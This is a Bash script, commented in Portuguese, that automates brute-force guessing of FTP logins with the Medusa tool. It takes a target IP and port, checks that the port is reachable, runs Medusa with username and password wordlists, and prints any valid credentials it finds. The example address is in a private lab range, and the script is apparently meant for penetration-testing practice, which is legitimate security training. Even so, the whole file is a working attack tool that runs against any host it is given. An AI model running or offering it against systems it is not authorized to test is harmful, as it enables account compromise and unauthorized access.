#!/bin/bash

################################################################################
# Script: Teste de Força Bruta em FTP com Medusa
# Descrição: Automatiza o ataque de força bruta contra um servidor FTP
# Uso: ./brute_force_ftp.sh <target_ip> [porta]
# Exemplo: ./brute_force_ftp.sh 192.168.56.102 21
################################################################################

# Cores para output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m' # No Color

# Validação de argumentos
if [ $# -lt 1 ]; then
    echo -e "${RED}[!] Uso: $0 <target_ip> [porta]${NC}"
    echo -e "${YELLOW}Exemplo: $0 192.168.56.102 21${NC}"
    exit 1
fi

TARGET_IP=$1
TARGET_PORT=${2:-21}
WORDLIST_USERS="wordlists/usernames.txt"
WORDLIST_PASS="wordlists/passwords.txt"
RESULTS_FILE="results/ftp_results_$(date +%Y%m%d_%H%M%S).txt"

# Criar diretório de resultados
mkdir -p results

# Verificar se Medusa está instalado
if ! command -v medusa &> /dev/null; then
    echo -e "${RED}[!] Medusa não está instalado. Instale com: sudo apt-get install medusa${NC}"
    exit 1
fi

# Verificar se as wordlists existem
if [ ! -f "$WORDLIST_USERS" ]; then
    echo -e "${RED}[!] Arquivo de usuários não encontrado: $WORDLIST_USERS${NC}"
    exit 1
fi

if [ ! -f "$WORDLIST_PASS" ]; then
    echo -e "${RED}[!] Arquivo de senhas não encontrado: $WORDLIST_PASS${NC}"
    exit 1
fi

# Exibir informações do teste
echo -e "${BLUE}╔════════════════════════════════════════════════════════════╗${NC}"
echo -e "${BLUE}║          TESTE DE FORÇA BRUTA - FTP (Medusa)              ║${NC}"
echo -e "${BLUE}╚════════════════════════════════════════════════════════════╝${NC}"
echo ""
echo -e "${YELLOW}[*] Alvo: ${NC}$TARGET_IP:$TARGET_PORT"
echo -e "${YELLOW}[*] Wordlist de Usuários: ${NC}$WORDLIST_USERS ($(wc -l < "$WORDLIST_USERS") entradas)"
echo -e "${YELLOW}[*] Wordlist de Senhas: ${NC}$WORDLIST_PASS ($(wc -l < "$WORDLIST_PASS") entradas)"
echo -e "${YELLOW}[*] Arquivo de Resultados: ${NC}$RESULTS_FILE"
echo ""

# Testar conectividade
echo -e "${YELLOW}[*] Testando conectividade...${NC}"
if ! timeout 3 bash -c "echo >/dev/tcp/$TARGET_IP/$TARGET_PORT" 2>/dev/null; then
    echo -e "${RED}[!] Não foi possível conectar a $TARGET_IP:$TARGET_PORT${NC}"
    exit 1
fi
echo -e "${GREEN}[+] Conectividade OK${NC}"
echo ""

# Executar Medusa
echo -e "${YELLOW}[*] Iniciando ataque de força bruta...${NC}"
echo -e "${YELLOW}[*] Timestamp: $(date)${NC}"
echo ""

medusa -h "$TARGET_IP" \
    -n "$TARGET_PORT" \
    -U "$WORDLIST_USERS" \
    -P "$WORDLIST_PASS" \
    -M ftp \
    -f \
    -v | tee -a "$RESULTS_FILE"

# Verificar resultados
echo ""
echo -e "${BLUE}════════════════════════════════════════════════════════════${NC}"

if grep -q "\[+\]" "$RESULTS_FILE"; then
    echo -e "${GREEN}[+] CREDENCIAIS ENCONTRADAS!${NC}"
    echo ""
    grep "\[+\]" "$RESULTS_FILE"
else
    echo -e "${YELLOW}[*] Nenhuma credencial válida encontrada${NC}"
fi

echo ""
echo -e "${YELLOW}[*] Teste concluído. Resultados salvos em: $RESULTS_FILE${NC}"
echo -e "${BLUE}════════════════════════════════════════════════════════════${NC}"
